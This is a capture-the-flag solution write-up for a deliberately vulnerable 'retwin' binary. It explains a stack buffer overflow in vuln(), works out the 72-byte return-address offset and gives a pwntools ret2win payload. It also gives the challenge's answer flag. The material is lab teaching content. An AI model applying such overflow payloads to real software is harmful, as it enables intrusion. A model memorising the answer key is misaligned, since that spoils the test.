# Solution — Diagnostic Tool

1. `checksec` / `file` on `retwin`: no PIE, no stack canary, NX enabled.
   `nm`/`objdump -t` shows an unreferenced `win()` function — never called
   from `main()`, which is the tell for a ret2win challenge.
2. Decompile `vuln()`:
   ```c
   void vuln(void) {
       char buf[64];
       puts("=== L3mOn Corp Diagnostic Tool ===");
       printf("Enter diagnostic code: ");
       read(0, buf, 0x100);          // reads up to 256 bytes into a 64-byte buffer
       printf("Received: %s\n", buf);
   }
   ```
   `read()` takes a fixed size (`0x100`) regardless of `buf`'s actual size —
   classic stack buffer overflow, and there's no canary to detect it.
3. Find the offset from the start of `buf` to the saved return address.
   `objdump -d --disassemble=vuln -M intel` shows:
   ```
   lea rax,[rbp-0x40]     ; buf lives at rbp-0x40 (64 bytes)
   ```
   So the layout above `buf`, going up the stack, is: 64 bytes of `buf`,
   then 8 bytes of saved `rbp`, then the return address.
   **Offset = 64 + 8 = 72 bytes.**
4. Since PIE is disabled, `win()`'s address is fixed and readable straight
   out of the binary: `nm retwin | grep ' win$'` → `0x4011f6`.
5. Build the payload: 72 bytes of padding, then the 8-byte little-endian
   address of `win()`, and send it as the "diagnostic code":
   ```python
   payload = b"A" * 72 + p64(0x4011f6)
   ```
   When `vuln()` executes `leave; ret`, it pops our fake return address off
   the stack and jumps straight into `win()`, which decodes the obfuscated
   embedded flag and writes it to stdout.
6. Flag: `L3m0n{r3t2w1n_st4ck_sm4sh_succ3ss}`

Automated in `solution/solve.py` (uses `pwntools`) — verified standalone
against `dist/retwin` with no external `flag.txt` or remote server.

**Intended skills:** recognizing an unbounded `read()` into a fixed buffer,
computing a stack offset from disassembly, basic ret2win with `pwntools`.
No ASLR/PIE bypass or canary leak required — appropriately "hard" for a
mixed-domain, generalist CTF rather than a pwn-specialist one.

## Included Solver

- [solve.py](solve.py)
